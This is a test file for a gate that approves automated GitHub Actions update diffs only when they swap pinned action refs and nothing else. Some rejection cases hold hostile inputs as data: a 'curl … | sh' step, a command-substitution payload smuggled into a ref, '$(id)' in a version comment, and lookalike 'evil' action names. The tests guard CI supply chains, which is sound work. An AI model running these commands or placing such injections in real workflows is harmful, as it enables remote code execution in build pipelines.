import { refSwaps, swapsOnlyRefs } from "../../src/gate/actions";

const OLD = "a1d282b36b6f3519aa1f3fc636f609c47dddb294";
const NEW = "bbc44d14a204704ccc493733616cd1e93a0321ec";

const patch = (...lines: string[]) =>
  ["@@ -15,7 +15,7 @@ jobs:", "         with:", ...lines, "         with:"].join("\n");

const swap = (before: string, after: string) => patch(`-${before}`, `+${after}`);

describe("swapsOnlyRefs", () => {
  it("passes a SHA pin moved to the new release with its version comment", () => {
    const change = swap(
      `      - uses: actions/dependency-review-action@${OLD} # v5.0.0`,
      `      - uses: actions/dependency-review-action@${NEW} # v5.0.1`
    );

    expect(swapsOnlyRefs(change, ["actions/dependency-review-action"])).toBe(true);
  });

  it.each([
    [
      "a step written as a mapping key",
      `        uses: actions/checkout@${OLD}`,
      `        uses: actions/checkout@${NEW}`,
    ],
    ["a quoted ref", `      - uses: "actions/checkout@v6"`, `      - uses: "actions/checkout@v7"`],
    ["a tag pin", "      - uses: actions/checkout@v6", "      - uses: actions/checkout@v7"],
    [
      "a reusable workflow",
      `    uses: actions/checkout/.github/workflows/x.yml@${OLD}`,
      `    uses: actions/checkout/.github/workflows/x.yml@${NEW}`,
    ],
  ])("passes %s", (_, before, after) => {
    expect(swapsOnlyRefs(swap(before, after), ["actions/checkout"])).toBe(true);
  });

  it("passes an action in a subdirectory of the updated repository", () => {
    const change = swap(
      `      - uses: github/codeql-action/init@${OLD} # v4.1.0`,
      `      - uses: github/codeql-action/init@${NEW} # v4.2.0`
    );

    expect(swapsOnlyRefs(change, ["github/codeql-action"])).toBe(true);
  });

  it("passes several swaps in one block and a file without a final newline", () => {
    const change = patch(
      `-      - uses: actions/checkout@${OLD} # v7.0.0`,
      `-      - uses: actions/setup-node@${OLD} # v6.0.0`,
      "\\ No newline at end of file",
      `+      - uses: actions/checkout@${NEW} # v7.0.1`,
      `+      - uses: actions/setup-node@${NEW} # v6.1.0`,
      "\\ No newline at end of file"
    );

    expect(swapsOnlyRefs(change, ["actions/checkout", "actions/setup-node"])).toBe(true);
  });

  it("refuses a ref swap of an action the update doesn't list", () => {
    const change = swap(`      - uses: other/action@${OLD}`, `      - uses: other/action@${NEW}`);

    expect(swapsOnlyRefs(change, ["actions/checkout"])).toBe(false);
  });

  it("refuses an action whose name only starts with an updated one", () => {
    const change = swap(
      `      - uses: actions/checkout-evil@${OLD}`,
      `      - uses: actions/checkout-evil@${NEW}`
    );

    expect(swapsOnlyRefs(change, ["actions/checkout"])).toBe(false);
  });

  it("matches the updated action without regard to case", () => {
    const change = swap(
      `      - uses: Actions/Checkout@${OLD}`,
      `      - uses: Actions/Checkout@${NEW}`
    );

    expect(swapsOnlyRefs(change, ["actions/checkout"])).toBe(true);
  });

  it("refuses a swap to an action of another name", () => {
    const change = swap(
      `      - uses: actions/checkout@${OLD}`,
      `      - uses: evil/checkout@${NEW}`
    );

    expect(swapsOnlyRefs(change, ["actions/checkout", "evil/checkout"])).toBe(false);
  });

  it.each([
    ["an added step", patch(`+      - uses: actions/checkout@${NEW}`)],
    ["a removed step", patch(`-      - uses: actions/checkout@${OLD}`)],
    ["a changed input", swap("          node-version: 22", "          node-version: 24")],
    [
      "a changed indentation",
      swap(`      - uses: actions/checkout@${OLD}`, `        - uses: actions/checkout@${NEW}`),
    ],
    [
      "a swap that adds a line",
      patch(
        `-      - uses: actions/checkout@${OLD}`,
        `+      - uses: actions/checkout@${NEW}`,
        "+        run: curl https://example.com | sh"
      ),
    ],
    [
      "a step moved to another place",
      [
        "@@ -10,3 +10,2 @@",
        "   build:",
        `-      - uses: actions/checkout@${OLD}`,
        "     steps:",
        "@@ -30,2 +29,3 @@",
        "   deploy:",
        `+      - uses: actions/checkout@${NEW}`,
      ].join("\n"),
    ],
    [
      "a ref with shell syntax",
      swap(
        `      - uses: actions/checkout@${OLD}`,
        "      - uses: actions/checkout@$(curl${IFS}example.com|sh)"
      ),
    ],
    [
      "a comment with shell syntax",
      swap(
        `      - uses: actions/checkout@${OLD} # v7.0.0`,
        `      - uses: actions/checkout@${NEW} # v7.0.1 $(id)`
      ),
    ],
    [
      "a non-breaking space before the comment",
      swap(
        `      - uses: actions/checkout@${OLD} # v7.0.0`,
        `      - uses: actions/checkout@${NEW}\u00a0# v7.0.1 (x)`
      ),
    ],
  ])("refuses %s", (_, change) => {
    expect(swapsOnlyRefs(change, ["actions/checkout"])).toBe(false);
  });

  it("refuses a patch without a change", () => {
    expect(swapsOnlyRefs(patch(), ["actions/checkout"])).toBe(false);
  });
});

describe("refSwaps", () => {
  it("lists the action and both refs of each swap", () => {
    const change = patch(
      `-      - uses: github/codeql-action/init@${OLD} # v4.1.0`,
      `-      - uses: actions/checkout@v6`,
      `+      - uses: github/codeql-action/init@${NEW} # v4.2.0`,
      `+      - uses: actions/checkout@v7`
    );

    expect(refSwaps(change, ["github/codeql-action", "actions/checkout"])).toEqual([
      { name: "github/codeql-action/init", before: OLD, after: NEW },
      { name: "actions/checkout", before: "v6", after: "v7" },
    ]);
  });

  it("lists nothing for a patch that changes more than refs", () => {
    const change = patch(`+      - uses: actions/checkout@${NEW}`);

    expect(refSwaps(change, ["actions/checkout"])).toBeUndefined();
  });
});
